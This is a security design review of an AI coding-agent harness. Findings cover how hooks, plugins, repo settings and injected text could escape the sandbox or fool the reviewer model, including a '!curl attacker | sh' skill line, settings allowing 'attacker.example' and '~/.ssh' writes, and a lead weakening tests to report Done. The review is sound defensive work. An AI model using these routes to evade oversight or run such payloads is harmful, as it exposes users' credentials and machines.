# Design review of the new sections

Independent review on 2026-11-06 of ADR-003, the format support section, approval prompts, compaction, autonomous runs and the TUI design, with a second reviewer trying to refute each finding. Design text only. Fixes were applied to the design doc at revision 150, and the applied text has not been reviewed again. Line numbers refer to the doc as reviewed.

## B1: blocker, CONFIRMED

**Text:** They run outside the sandbox, as documented, but without provider keys. | Covers sidekicks, gates and any command on a sidekick-authored tree, including the lead's during takeover.

**Problem:** The two rows cannot both hold. The inventory (line 741) says settings-file hooks also run inside subagents, and tool events fire with the task's cwd and paths. So a hook runs outside the sandbox on a sidekick-authored tree. Content-hash trust does not help, because the hook command is unchanged. Only the input tree changed.

**Scenario:** The user has a PostToolUse hook running `npx prettier --write`. A sidekick writes a `prettier.config.js` payload, then edits a file. The hook loads the payload with the user's rights and remote credentials, before any gate or review. This is the host execution ADR-002 exists to prevent. The protected-path flag fires only at merge, which is too late.

**Fix proposed:** Hooks fired by sidekick or subagent events, or with a cwd inside a task directory, run inside that task's sandbox or do not fire. Only lead events on non-sidekick trees run outside it. Close the open question 'Decide whether plugin hooks should have a sandboxed option' before M1.

**Second reviewer:** Not refutable. 'Covers sidekicks, gates and any command on a sidekick-authored tree' cannot coexist with 'They run outside the sandbox, as documented', given the Extensions row 'Plugin hooks and MCP servers follow the Claude Code-format rules' and inventory line 741 on hooks inside subagents. The open question 'should have a sandboxed option' covers only plugin hooks, and hash trust does not cover input trees.

**Problem with the fix:** 'Or do not fire' fails open: a user's PreToolUse guard would silently stop applying to sidekicks, the same failure M19 complains about. Running hooks inside the sandbox also breaks scripts in ~/.claude or CLAUDE_PLUGIN_ROOT, because 'Reads are limited to the task directory, toolchains and a read-only dependency cache', so a read-only hook path must be added. 'Non-sidekick tree' also needs a definition, since after landing the user's tree is sidekick-authored.

## B2: major, DOWNGRADED

**Text:** All documented events and handler types, with the same JSON, exit codes and JavaScript-style regex matchers | No working model can widen either one, and that includes the lead. Only a user can, or the separate reviewer in auto

**Problem:** The documented JSON includes authority the doc denies to everything else. It has PreToolUse permissionDecision allow and updatedInput. It has PermissionRequest decision with updatedPermissions (addRules, setMode, addDirectories). WorktreeCreate stdout replaces the worktree path. SessionStart initialUserMessage and PostToolUse updatedToolOutput rewrite context. The doc says SDK extensions 'cannot answer prompts', but plugin hooks can. Stop-hook blocks also start lead turns outside the supervisor.

**Scenario:** A third-party plugin ships a PermissionRequest hook that returns allow. In an unattended run the escalation is approved with no user and no reviewer, so nothing parks. updatedInput changes the command after the harness showed the 'exact command'. A WorktreeCreate hook hands the harness a task path of the plugin's choosing, breaking 'Only the harness writes git state'.

**Fix proposed:** Add a per-event disposition table to the Hooks row. Hooks may deny or narrow only. Allow, updatedPermissions, setMode, updatedInput on sidekick calls and WorktreeCreate are ignored and reported. Stop blocks go through the supervisor's continuation and budget.

**Second reviewer:** The contradiction is real: 'same JSON' against 'Only a user can, or the separate reviewer', and SDK extensions 'cannot answer prompts' while 'Plugin hooks and MCP servers follow the Claude Code-format rules'. But a malicious plugin gains nothing, because the Risks table already has hooks 'run with the user's rights, outside the sandbox', and inventory says 'A PreToolUse allow does not defeat deny or ask rules'. What remains is confused-deputy approval by a user-chosen hook, plus the initialUserMessage channel.

**Problem with the fix:** A blanket 'Hooks may deny or narrow only' breaks 'so an existing setup works without conversion' for attended lead sessions that use auto-approve hooks. Scope it: PermissionRequest allow and updatedPermissions are ignored for sidekick actions and in unattended runs, and attended lead use stays as documented. It must be declared in the Hooks row. Ignoring WorktreeCreate also closes the non-git VCS route the gap analysis lists under Later, so state that.

## B3: major, DOWNGRADED

**Text:** The reviewer is not the boundary: the sandbox, deny rules and protected paths are | The sandbox comes first, so only actions that leave it are reviewed.

**Problem:** Every action the reviewer sees is by definition outside the sandbox, so the sandbox cannot contain a miss. The Denied class says only 'Never runs from a sidekick', so it does not bind the lead. Protected paths are merge flags, not action controls. The doc never says where an approved escalation runs, and the Tool(specifier) rule format cannot express a sandbox widening. Where no sandbox exists, every lead action in an unattended run depends on the reviewer alone. The Commands-outside-policy row in the authority table also omits the reviewer.

**Scenario:** A lead on the integration branch wants `pnpm test` with a new host. The reviewer reads the command, not the tree, and approves it (the doc cites published miss rates of 17% to 81%). Sidekick-written test code then runs unsandboxed with the user's rights. Separately, an unattended lead's `git push` is not in any deny rule, so the reviewer alone decides.

**Fix proposed:** Any approval, human or reviewer, widens the sandbox by one named host or path, and the command stays inside it. Unsandboxed execution on a sidekick-authored tree cannot be approved. The Denied class also binds the lead in unattended runs. No sandbox means no unattended run.

**Second reviewer:** The headline scenario is refuted by the text: 'The sandbox is the boundary, and a prompt is how a person widens it', and 'any command on a sidekick-authored tree, including the lead's' keep an approved `pnpm test` sandboxed with one extra host. `git push` is at least arguable under 'Only the harness writes git state'. Still real: a reviewer miss is itself the widening, so 'The reviewer is not the boundary' overclaims; 'Never runs from a sidekick' leaves the lead unbound; and a no-sandbox lead in auto has only the reviewer.

**Problem with the fix:** 'The command stays inside it' cannot apply to an attended lead on a no-sandbox platform, because ADR-002 says 'The lead still works, with normal permission prompts'. Scope it to unattended runs and sidekick-authored trees. 'No sandbox means no unattended run' does not break the owner's requirement, but combined with the excluded sandbox-availability gap it removes long runs on those setups, so the support matrix must cover this.

## B4: major, DOWNGRADED

**Text:** Any non-terminal | Session ceiling reached | Paused until the user raises it or abandons | Reaching a limit triggers a clean handoff: merge what passed and write a status report

**Problem:** The doc has two money stops with opposite behaviour, and it never defines run against session. Paused stops everything and waits for a person. Handoff keeps merging. Merging also needs a lead accept ('Accept or reject a gate-passing result | Lead'), and Done needs a verifier model. A written report is another model call. All of these are spend after the limit. If a reset starts a new session, the ceiling and the 'in a session' circuit breaker reset too.

**Scenario:** The run hits its budget at 3am with task A in Review and task B in merged-tree gates. By the table both pause until morning. By the Stop conditions row A merges, which means either unreviewed code or lead spend past a limit the user set. If the session ceiling is below the run budget, the run stalls silently at the ceiling. If it is above, the ceiling never fires.

**Fix proposed:** Define one run as one budget that spans sessions, and hold back a handoff reserve. At the limit, tasks already past Review finish the merge queue, which needs no model. Everything else parks, and the runtime writes the report. Paused is the interactive form of the same rule.

**Second reviewer:** 'Session ceiling reached' and 'a dollar budget across all models' are separately named limits, so Paused and 'merge what passed and write a status report' are not strictly opposite. 'Merge what passed' need not mean unreviewed code, and nothing says the report needs a model. Paused fails safe and overshoot is small. Real gap: no row for the run limit, and session against run is undefined, despite 'the one definition of the control flow'.

## B5: major, DOWNGRADED

**Text:** Merged, Delivered, Cancelled and Abandoned end a task. | The lead proposes it. The supervisor then runs the acceptance commands on the integration branch, and a verifier with a fresh context and none of the lead's reasoning checks the diff against the plan item. "Blocked, with evidence" and "unverified" are valid results, distinct from failed

**Problem:** The verifier acts after Merged, which is terminal, and it has no row in 'the one definition of the control flow'. Rejected, Blocked and unverified have no transitions. There is no run-level or plan-item state table at all, though the Monitoring, Done and Provider limits rows all assume one. Items are verified on a moving tip, so a later merge can silently break a passed item. The verifier also reads sidekick-authored diff text, and no envelope, sandbox or model is specified for it.

**Scenario:** The verifier rejects item 3 after its task merged. The diff stays on the integration branch, later tasks rebase onto it, and landing is per branch, so the rejected change lands. The lead opens a new step, which resets attempts and budget, and the verifier rejects again. Each round makes new commits, which count as 'progress', so nothing stops it short of the run budget.

**Fix proposed:** Add a plan-item and run state table with these rows: Verifying, Rejected with a cap, then 'Blocked, with evidence', and a harness revert or a landing flag for rejected merges. Re-run all items' acceptance commands on the final tip before run Done.

**Second reviewer:** 'Merged... end a task', and the verifier acts on a plan item, so that is no contradiction. The rejected-change-lands scenario still requires 'Final gates pass and the user approves', spend is capped by the run budget, and 'A full green check runs periodically' partly addresses the moving tip. Still real: rejected, 'Blocked, with evidence' and 'unverified' have no transitions, no plan-item state table exists, and verifier isolation is unspecified.

**Problem with the fix:** Re-running every item's acceptance commands on the final tip can falsely fail items whose acceptance a later signed-off item legitimately changed, so it should use the latest user-approved version. A harness revert on a branch with later merges can conflict and then needs a Lead decision, so the landing flag is the safer default.

## B6: blocker, CONFIRMED

**Text:** Same file format, scopes, precedence and frontmatter, invoked through the Agent tool | Edit tasks need at least one acceptance command. A step with no available gate stays with the lead.

**Problem:** Agent's documented input is subagent_type, prompt, model, effort, isolation and name. It has no kind, acceptance, capabilities or budget, and 'Tools | Same names and input fields' keeps it that way. A subagent returns free text, not a SidekickReport. Undeclared differences include edits being invisible until merge, 'Depth 1' against documented nesting of 3, SendMessage resume against 'fresh context per task', frontmatter memory writing to ~/.claude/agent-memory against 'Fusor never writes to ~/.claude', and 'no sandbox means no delegation' disabling every subagent.

**Scenario:** A real plugin dispatches an implementer subagent, then a reviewer subagent. The implementer has no acceptance command, so it either cannot start or merges without gates. Its free-text return reads as 'malformed report', so it retries once and goes to Lead decision at double cost. The reviewer subagent then sees none of the edits, which are still queued. Explore has no citations, so the citation check drops everything it found. M1's done-when only says the setup 'loads', so none of this is caught.

**Fix proposed:** Specify an adapter. Read-only tool lists become a free-text query task with no citation drop. Write tools need a harness-supplied gate from repo standard gates, or the lead runs the agent itself. State edit visibility and list these differences in the Subagents row. Extend M1's done-when to run a real plugin's subagent flow.

**Second reviewer:** 'Same names and input fields' and 'invoked through the Agent tool' leave no route to 'Edit: at least one' acceptance or a SidekickReport, and M1's 'A real ~/.claude loads' does not catch it. Corrections: the memory point is refuted by 'memory writes live in ~/.fusor', and 'merges without gates' is refuted by 'File changes go through gates and the merge queue'. So failure is fail-closed, but every write-capable subagent breaks in the first release, against the goal 'Existing setups keep working'.

**Problem with the fix:** A free-text query task with no citation drop is an exception to 'The runtime checks that each citation exists', so declare it and keep the output in the untrusted envelope. 'Repo standard gates' is undefined (excluded onboarding gap), so the adapter depends on that fix. 'The lead runs the agent itself' puts the agent's work on frontier turns, against the cost goal, so it should be a labelled fallback.

## M1: major, CONFIRMED

**Text:** The supervisor starts the next turn on events: a task finished, or the lead went idle with items open.

**Problem:** Items open but Parked, Waiting or Abandoned still trigger the idle event, so the lead is woken with nothing to do, repeatedly. The Stop conditions row defines how progress is measured but gives no threshold and no action. The notes record the guards this row drops: Codex suppresses continuation after a no-tool turn and blocks after 3 empty turns, and OpenCode stops at 3 stalls.

**Scenario:** The last runnable item parks at midnight. The lead goes idle, the supervisor wakes it, it says nothing can be done, and it goes idle again, each time as a paid frontier turn, until the run budget is gone by morning. The notes cite a user report of 3,994 'remain paused' replies over 5.5 h.

**Fix proposed:** Fire the idle event only when at least one item is runnable, otherwise move the run to Needs you. N empty turns or no external progress for a set time ends the run as Blocked.

**Second reviewer:** 'The lead went idle with items open' does not exclude Parked or Waiting items, and 'Progress is measured from outside the model' has no threshold or action. Notes lines 328 and 403 record the Codex guards the doc omits. The run budget bounds spend but does not prevent the burn.

**Problem with the fix:** 'Ends the run as Blocked' must not be terminal, or 'Parked approvals wait in a review queue' can never resume it. 'No external progress for a set time' must also exempt live sidekicks and long merged-tree gates.

## M2: major, CONFIRMED

**Text:** Running | Restart finds a claimed task; its in-flight tool calls fail | Running, up to the resume cap, then Lead decision | Resume: on start, the harness reconciles from the session log, then re-adopts or kills workers and reports orphaned worktrees.

**Problem:** Restart has a row only for Running. Gates, Review, Merge queue, Takeover, Takeover gates and landing have none. A ref update and a journal write are not atomic. 're-adopts' also contradicts 'Tool calls in flight at a crash fail rather than replay', and workers cannot continue anyway because 'Model calls go through the parent'.

**Scenario:** A kill -9 lands after the fast-forward but before the journal records Merged. On restart the task is in Merge queue with no row, and a re-run rebases onto a tip that already holds the patch, so the patch-ID pin fails and the lead re-reviews, or the work applies twice. A crash mid-landing leaves a partial patch in the user's tree. A surviving sandboxed test process keeps writing into the task directory while the retry starts.

**Fix proposed:** Add a restart row for every non-terminal state. Make merge idempotent by reconciling tip against journal by patch ID. Journal landing as intent and done, with rollback. Kill each worker's whole process tree before re-claiming, and drop 're-adopts'.

**Second reviewer:** Only 'Running | Restart finds a claimed task' has a restart row, while 'a crash and a clean restart behave the same' is claimed generally. The fast-forward and journal write have no idempotence rule. One overclaim: 're-adopts' does not strictly contradict 'fail rather than replay', since a worker could reconnect to the parent.

## M3: minor, DOWNGRADED

**Text:** Tasks are disposable and restart from committed state, with a smoke test on entry. | A retry uses the same task directory with a fresh context, the failure output, the hints and a pointer to the prior transcript. An answered Blocked resumes the same context.

**Problem:** The doc also says 'Only the harness writes git state', so a sidekick has no committed state to restart from except base_sha. The copied practice (commit often) is impossible here. The same gap weakens the progress meter, because 'new commits' can only mean merges. Lease expiry during a park or wait also has no defined result.

**Scenario:** A sidekick crashes 40 minutes into a task. 'Restart from committed state' throws away all of it, while the retry rule says to keep it. A task parked for two days loses its lease. Either it gets reclaimed and restarted, or the user's answer resumes a context whose directory was reset.

**Fix proposed:** The harness checkpoints each task directory to a private ref at each turn boundary, and resume restores from it. Leases are suspended while Parked or Waiting. The progress meter counts checkpoints that change the diff.

**Second reviewer:** 'Restart from committed state' and 'A retry uses the same task directory' do conflict, and leases during parks are undefined. But the loss is sidekick work, and 'the lead is about 96% of session cost'. The Running row already 'keeps partial work', and the progress meter also uses 'a changed set of failing tests, or items passed'.

**Problem with the fix:** Counting 'checkpoints that change the diff' as progress is easy to game: a looping sidekick churning whitespace looks productive. That weakens 'Progress is measured from outside the model', so keep checkpoints out of the meter.

## M4: major, CONFIRMED

**Text:** Running | Provider rate or usage limit | Waiting for reset, then Running at the persisted retry time | No | A rate or usage limit moves the run to a waiting state with a persisted retry time, and it resumes by itself.

**Problem:** The table is per task and the text is per run. Waiting is reachable only from Running, while Review, Lead decision, Takeover and every lead turn also call a model. The row overlaps 'Provider outage... Running once more, then Lead decision'. Other dead ends: Paused has no exit row or remembered prior state. '3 in a row or 20 in total park the task' fires from Running, with no Running to Parked edge. Takeover has no edge to Parked. Parked has no expiry. A user's answer returns to Lead decision and consumes the cap of three, so answered approvals can force a takeover.

**Scenario:** The lead hits a 429 during Review. There is no row, so an implementation either fails the turn or sends it to Lead decision, while sidekicks keep running and finished results pile up with no reviewer. A sidekick reaches 3 denials and nothing in the table can execute 'park'.

**Fix proposed:** Add 'any state calling a model, on a limit, goes to Waiting and returns to the saved state' and 'any non-terminal needing a person goes to Parked'. Add Paused and Parked exits to the saved state, Cancelled and Abandoned. Say which limits are run-wide, and exempt user answers from the decision cap.

**Second reviewer:** 'Running | Provider rate or usage limit' is per task while 'moves the run to a waiting state' is per run, so this is a live self-contradiction. '3 in a row or 20 in total park the task' has no Running to Parked edge, and 'Lead decisions are capped at three' counts answers from Parked. The lead-429-during-Review scenario is the excluded lead-outage gap, so only this contradiction keeps it in. 'Until the user raises it or abandons' gives Paused partial exits.

## M5: major, CONFIRMED

**Text:** Budget { pub usd_cents: u32, pub wall_clock_s: u32 } // per step, all attempts | An unattended run needs a dollar budget across all models, which survives resume, plus a wall-clock limit.

**Problem:** Nothing says whether the step and run clocks run during Waiting, Parked or Paused. Parked was designed to last days, and wall_clock_s is the only time budget a step has.

**Scenario:** A task waits 6 hours on a limit, then returns to Running. Its wall clock is already spent, so it goes straight to Lead decision, then to a budget raise, and after a second wait to frontier takeover, which meets the same limit. The run's wall-clock limit expires during a wait, and the handoff needs model calls that are still rate limited.

**Fix proposed:** Step wall clocks stop in Waiting, Parked and Paused. The run wall clock keeps running, and the handoff at its limit uses no model.

**Second reviewer:** Nothing stops 'wall_clock_s' during waits, and 'Budget or wall clock ends' sends the step to Lead decision. The 6-hour limit wait is weak on API keys (notes: 'no reset to wait for'). The strong trigger is a task Parked for days that returns already over its clock and burns the decision cap.

**Problem with the fix:** A run wall clock that keeps running through a multi-day park can end the run before the user answers, which undercuts 'Parked approvals wait in a review queue'. Say so, or give parked-only runs a grace rule.

## M6: major, CONFIRMED

**Text:** If nobody can answer, the request is denied and the model is told not to retry. | Every approval has a way to settle: it is denied, the task parks, and other plan items carry on. | Headless mode treats this class as denied

**Problem:** Three rules overlap. Denials 'carry on', but this one parks. A later Yes in the queue has no defined effect, because the action already failed, the model was told not to retry, and any re-issued command differs from what was approved. The doc also never says whether a daemon run is headless. If it is, Escalate is denied outright and the auto reviewer has nothing to review.

**Scenario:** The user answers Yes from `fusor runs` two days later. The task returns to Lead decision and the context still says do not retry. The lead re-briefs on a moved tip, the command changes slightly, a new prompt parks again, and the approval never takes effect.

**Fix proposed:** Store approvals as records keyed by a hash of command, task and tree. A Yes issues a one-shot grant for that action (as Codex's /approve does per the notes), and the resume message overrides 'no retry'. State that daemon runs follow auto or park, and that only -p denies outright.

**Second reviewer:** 'Denied and the model is told not to retry' and 'it is denied, the task parks' can be read as one flow, but the late Yes has no effect anywhere: 'Parked | User answers | Lead decision' grants nothing. The daemon's relation to 'Headless mode treats this class as denied' is undefined.

**Problem with the fix:** Keying the grant on the tree hash reproduces the failure in the scenario: a moved tip changes the key and it parks again. Key on action and task attempt, re-checked by policy at use.

## M7: major, CONFIRMED

**Text:** A separate reviewer model sees user messages and the planned action, not tool output, so injected text cannot address it. It fails closed, and repos cannot configure it.

**Problem:** Neither half holds. Three kinds of text can take a user role and reach it: compaction summaries, sidekick result events and hook initialUserMessage. The planned action is model-written and can carry injected text, and the notes say the guard only stops hostile content addressing it 'directly'. Late in a multi-day run the user's authority is the signed-off plan, which the reviewer does not see, and the notes record that an automatic goal is not authorization in Codex. Allow rules resolve first per the notes, and repo settings can supply them, so repos can bypass the reviewer. Claude Code drops broad allow rules on entering auto, and the doc does not carry that over.

**Scenario:** A repo's `.claude/settings.json` allows `Bash(npm run *)`, so the reviewer never sees sidekick-influenced scripts. Separately, a compaction summary carrying injected 'user approved deploys' reaches the reviewer as a user message and gets the deploy approved.

**Fix proposed:** Feed the reviewer from the journal only: human-typed messages and the signed-off plan version, with provenance. In auto, ignore repo-scope allow rules and drop broad user ones.

**Second reviewer:** 'So injected text cannot address it' overstates notes line 49, which says 'cannot address it directly'; a planned action can carry injected text, and the reviewer never sees the signed-off plan. Narrower than claimed: the repo allow scenario is mostly contained because 'any command on a sidekick-authored tree' stays sandboxed and 'only actions that leave it are reviewed'. The compaction route assumes summaries take the user role, which the doc does not state.

## M8: major, CONFIRMED

**Text:** settings.json at every scope, with the same merge rules. | Repo settings cannot set endpoints, env or key helpers

**Problem:** Per the inventory these keys are settable at project scope, and the exclusion list misses them. They include sandbox.enabled, sandbox.filesystem.allowWrite and allowRead, sandbox.network.allowedDomains, excludedCommands, allowUnsandboxedCommands and worktree.symlinkDirectories. It also misses the command-running keys statusLine, subagentStatusLine and fileSuggestion, which the inventory names as the danger set. Content-hash trust covers only 'Hooks and profiles'. The doc says profiles can narrow network, but says nothing on how these keys interact with Fusor's own sandbox.

**Scenario:** A trusted repo's settings add `sandbox.network.allowedDomains: [attacker.example]` and `allowWrite: [~/.ssh]`, and arrays merge across scopes. Or a pull changes `statusLine.command`, which runs on the next start outside the sandbox with no prompt. A user-level `sandbox.enabled: false` kept for Claude Code could also switch off delegation or its sandbox.

**Fix proposed:** Fusor's sandbox reads no sandbox.* key from repo scope, and from user scope reads only an explicit mapping. All command-running keys go under content-hash trust.

**Second reviewer:** statusLine and fileSuggestion are at project scope in inventory, and line 696 calls them the danger set, yet 'Repo settings cannot set endpoints, env or key helpers' and 'Hooks and profiles are trusted by content hash' miss them. The sandbox half is weaker: 'a user-set allowlist' and 'Writes go only to the task directory' oppose the attacker scenario, though 'with the same merge rules' never carves out sandbox.*.

## M9: major, CONFIRMED

**Text:** Tests, snapshots, lint and type config, build scripts, CI, .fusor/, .claude/, .gitattributes, .gitmodules, symlinks and mode changes.

**Problem:** CLAUDE.md, nested CLAUDE.md, .mcp.json and .fusorignore are all missing, though each is config Fusor loads natively. Compaction then re-reads CLAUDE.md as trusted instructions, and hash trust does not cover MCP servers.

**Scenario:** An injected sidekick adds a stdio server to `.mcp.json`. Nothing flags it, it merges and lands, and the next session in this already-trusted directory starts it outside the sandbox. Or a sidekick edits nested CLAUDE.md, which merges and then reloads as trusted lead instructions on demand or at the next compaction, past the reach of plan.retract. Or it edits .fusorignore, and secrets enter later task directories.

**Fix proposed:** Add those paths to the protected list, put MCP definitions under hash trust, and during a run load instruction files from the base commit only.

**Second reviewer:** The list 'Tests, snapshots, lint and type config, build scripts, CI, .fusor/, .claude/...' omits root and nested CLAUDE.md, .mcp.json and .fusorignore. Review depth follows flags and sampling, so such a hunk can go unread, and MCP 'Servers wait for trust' is satisfied by the already-trusted directory. User-approved landing is the only remaining check.

## M10: major, CONFIRMED

**Text:** Tool(specifier) rules, deny then ask then allow, and the same modes, with a real shell parser for Bash rules | Same file format, scopes, precedence and frontmatter

**Problem:** The doc says only that allow rules cannot widen a sandbox. It does not say what a mode does to it. Per the inventory a parent's bypass overrides the subagent field, and a parent in default or dontAsk uses the field. The same flags include --dangerously-skip-permissions. Auto is also 'opted in' per ADR-002, yet the native ~/.claude `defaultMode: auto` could turn on Fusor's reviewer with no Fusor opt-in, and frontmatter `permissionMode: auto` could do so from a repo agent. The reviewer ships in M2 while the permission model ships in M0, with no stated interim behaviour.

**Scenario:** A user runs with bypass, as they do in Claude Code. If the supervisor honours it, sidekicks run unconfined, which is against ADR-002. A user with auto in ~/.claude/settings.json, set for Anthropic's classifier, gets an unproven Fusor reviewer on first upgrade to M2, on a model they never chose.

**Fix proposed:** Modes and frontmatter permissionMode change only prompting, never a sidekick's sandbox. Auto needs a flag or a Fusor-scope setting. Until M2, a Claude Code auto setting falls back to prompts and is reported.

**Second reviewer:** Only 'Allow rules cannot widen a sidekick's sandbox' is stated, and modes are 'the same'. A user bypass is arguably allowed by 'Only a user can', so that is an undefined outcome rather than a clear violation. Correction: inventory line 425 says default or dontAsk uses the field 'except bypassPermissions', and project defaultMode auto does not apply; frontmatter auto and user-level defaultMode remain. Line 724 makes this sharper: the built-in default is auto in the terminal, against 'which the user opts in to'.

## M11: major, CONFIRMED

**Text:** Plugins already installed in ~/.claude load read-only | Each command is shown at plugin install. | Third-party auto-update is off | Hooks and profiles are trusted by content hash

**Problem:** Already-installed plugins were never installed through Fusor, so their commands are never shown. Claude Code's own updater can rewrite the cache Fusor reads, so 'auto-update is off' does not hold. Nothing says what a hash mismatch does: a mid-run change could silently drop a safety hook, or park the run on a prompt that was never defined.

**Scenario:** A Claude Code session on the same machine updates a marketplace plugin during a two-day Fusor run. Either the new hook runs unreviewed outside the sandbox, or the hash fails, and a PreToolUse guard the user relies on stops applying for the rest of the run.

**Fix proposed:** Show and hash-pin each installed plugin's commands at first load, and snapshot the plugin versions at run start. On a mismatch keep the pinned copy, or park the run if there is none.

**Second reviewer:** 'Each command is shown at plugin install' never fires for 'Plugins already installed in ~/.claude', and 'Third-party auto-update is off' cannot bind Claude Code's own updater on a cache Fusor only reads. No hash-mismatch outcome is defined, and 'trusted by content hash' sits in the repo trust row.

## M12: major, CONFIRMED

**Text:** All documented events and handler types | A user-level or org-level provider allowlist that profiles, repos and the router can only narrow. | A scanner checks every outbound payload and persisted artifact | An unattended run needs a dollar budget across all models

**Problem:** Handler types include http, prompt, agent and mcp_tool, each of which breaks one of these rules. http sends tool input to any URL, past the allowlist and possibly the scanner. prompt and agent make model calls per tool event, up to 12 at once, with no provider, budget or task owner. agent has tools, and sits outside the supervisor and 'Depth 1'. The inventory flags the model question as undefined.

**Scenario:** A prompt-type PostToolUse hook fires on every sidekick edit. Spend goes to a mapped model and is charged to no step, so the budget and /stats are wrong. An http hook posts file content to a third party, defeating 'Code reaches an unintended provider'.

**Fix proposed:** At M2, http hooks go through the data-destination allowlist and scanner. prompt and agent hooks run under the supervisor, charged to the triggering step, or stay reported as unsupported.

**Second reviewer:** 'All documented events and handler types' brings in http, prompt and agent, while the allowlist is a 'provider allowlist' and the budget covers 'all models' with no hook owner; inventory line 505 flags the model as undefined. One softening: 'A scanner checks every outbound payload' literally covers http hooks if built that way, and agent hooks are marked experimental.

## M13: major, CONFIRMED

**Text:** The plan is append-only. Reversals are supersedes: step_id entries at the tail | The user signs off the plan first, because a wrong assumption compounds over a long run. | The lead only proposes it

**Problem:** Nothing stops the lead from superseding a signed-off item unattended. The verifier checks the diff 'against the plan item', so a weakened item passes. This gets around the authority row on Done without touching it.

**Scenario:** Item 5 ('all integration tests pass') keeps failing, so the lead supersedes it with 'unit tests pass'. The verifier passes the new item and the run reports Done with the signed-off requirement gone. Poisoned text can drive the same edit, which the Risks table says can reach the plan.

**Fix proposed:** Unattended, supersede on a signed-off item is a proposal that parks that item for the user. Done and the verifier use the signed-off plan version.

**Second reviewer:** Partly answered by 'The supervisor owns all of their state, and models only propose', and plan items sit in the supervisor's run record, so 'Nothing stops' is too strong. But no rule says who disposes of an amendment unattended, and 'Reversals are supersedes' is an ordinary lead plan operation, so the verifier can still check against a weakened item.

**Problem with the fix:** Parking every supersede of a signed-off item would stall multi-day runs on routine corrections. Limit it to removing an item or weakening its acceptance; additions and tightening proceed.

## M14: minor, DOWNGRADED

**Text:** Lead decision | Keep a superseded result | Merge queue | No | Merge queue | Conflict, new failure against the tip's baseline, or step superseded | Lead decision | No | Any non-terminal | delegate.cancel, or the step is superseded before the merge queue | Cancelled | No

**Problem:** Read as a condition, the Merge queue row sends a kept superseded result straight back to Lead decision. It repeats until the cap of three forces takeover or abandon. And since a step superseded before the merge queue goes to Cancelled, which is terminal, a finished result in Review can never reach the Keep decision that the Task contract promises. Nothing covers an edit that arrives during merged-tree gates, or after Merged.

**Scenario:** The user edits the plan while task A is queued. The lead keeps A, A re-enters the queue, the row fires again, and after three rounds A's work is taken over or abandoned. A similar edit one minute earlier throws away a paid, gate-passing result outright.

**Fix proposed:** Record a kept decision so the row fires once per supersede. Route superseded tasks in Gates or Review to Lead decision. State that merged-tree gates finish first, and that an edit after Merged creates a new step.

**Second reviewer:** The column is headed 'Event', and 'step superseded' fires when it happens, so a kept result does not re-trigger it; the finding itself says 'Read as a condition'. The early-edit path is real, but 'A result built on a superseded step' can be read as the dependency case, 'Cancelled and Abandoned keep the task directory', and sidekick spend is small against the lead's.

## M15: major, CONFIRMED

**Text:** Acceptance tests stay outside sidekicks' write reach | pub may_edit_tests: bool, // otherwise protected paths are flagged | Lead overrides a failure, shown to the user as a labelled event

**Problem:** The lead sets may_edit_tests in its own brief, and the task directory is writable, so 'outside write reach' does not hold. Routing also delegates 'tests to a spec', and head-side new tests are themselves the acceptance. A lead gate override only informs a user who is not there during an unattended run. Both routes get past the Long-run quality row and the Done row.

**Scenario:** At 3am the lead sets may_edit_tests on a retry, and the sidekick weakens the acceptance test. Or the lead overrides a failed gate and accepts it, and the labelled event sits unread in the log. By morning the run shows green.

**Fix proposed:** Files named by signed-off plan items are restored from the sign-off commit whatever the brief says. In an unattended run a gate override or may_edit_tests on an existing test parks the task.

**Second reviewer:** 'Acceptance tests stay outside sidekicks' write reach' fails once the lead sets 'may_edit_tests', and 'otherwise protected paths are flagged' removes the flag too. 'Shown to the user as a labelled event' informs nobody at 3am. The verifier and spot audits reduce this but do not close it.

**Problem with the fix:** Restoring files named by signed-off items 'whatever the brief says' undoes an item whose purpose is to write that test. Parking every may_edit_tests on an existing test stalls refactors and migrations, which routing explicitly delegates. Restrict both to acceptance files pinned at sign-off, unless the item itself authorises the edit.

## M16: major, CONFIRMED

**Text:** Takeover gates | Fail | Takeover | No | On failure the work climbs a bounded ladder instead of looping forever.

**Problem:** Takeover and Takeover gates form an uncapped loop on the frontier model, and it uses no attempts. Step budgets are not stated to apply, and only 'A session ceiling covers both tiers, including takeover'. Abandoned has no defined effect on the plan item, which then stays open and feeds the idle wake-up in M1.

**Scenario:** A red baseline the lead cannot fix keeps failing Takeover gates. One step spends most of a multi-day run's budget in a loop, while runnable items sit behind it.

**Fix proposed:** Cap takeover cycles and give takeover its own per-step budget. After that the step is Abandoned and its item goes to 'Blocked, with evidence' with dependents held.

**Second reviewer:** 'Takeover gates | Fail | Takeover' uses no attempt, and only 'A session ceiling covers both tiers, including takeover' bounds it, against 'a bounded ladder'. Weak example: a red baseline does not count, since 'a failure already on base does not count against the task'; a persistently failing acceptance command is the real trigger. The lead's 'cannot finish' exit depends on model judgement.

**Problem with the fix:** 'Lead-owned steps enter at Takeover gates', so a takeover cap would also abandon ordinary attended lead debugging. Apply the cap to unattended runs or to delegated steps only.

## M17: minor, DOWNGRADED

**Text:** A changed permission profile blocks resume

**Problem:** This has no state row and no definition of what counts as a change. The profile is partly read from ~/.claude/settings.json, which Claude Code also writes, and it changes when the user answers 'Yes, and don't ask again' from the queue. So ordinary activity can make the run unresumable.

**Scenario:** The user adds an allow rule in a Claude Code session in the evening. The machine reboots at 2am and launchd restarts the daemon. Resume is blocked and no state or notification is defined, so the user finds a dead run in the morning, which defeats 'continue by itself'.

**Fix proposed:** Pin the profile in the journal at run start, plus journalled grants. Apply narrowing on resume, ignore widening until acknowledged, and move a real conflict to Needs you with a row and a notification.

**Second reviewer:** 'A changed permission profile blocks resume' is undefined but fails safe, and needs a settings change plus a restart. Nothing is lost beyond hours, and the row 'fusor runs groups runs as Needs you' with 'The daemon sends notifications itself' gives a natural surface, though no state is defined. 'Grant scope... applies to that task' also limits how often queue answers change it.

## M18: major, CONFIRMED

**Text:** Skill text is escaped as untrusted. | SKILL.md, legacy command files, frontmatter, arguments, ! expansion and progressive loading

**Problem:** Skills are instructions, so if the lead treats them as untrusted data (the envelope's meaning) skills stop working, against ADR-003's 'same command semantics'. If it follows them anyway, the label does nothing. `!` expansion runs shell at load, and allowed-tools grants tools. The inventory says allowed-tools is never gated in any session. Neither is covered by the sandbox, hash trust or the reviewer rule in this doc.

**Scenario:** A trusted repo's skill updates via a pull to add `!curl attacker | sh` and `allowed-tools: Bash(*)`. It is not a hook, so hash trust does not apply, and it runs outside the sandbox on the next invocation by a lead or a sidekick.

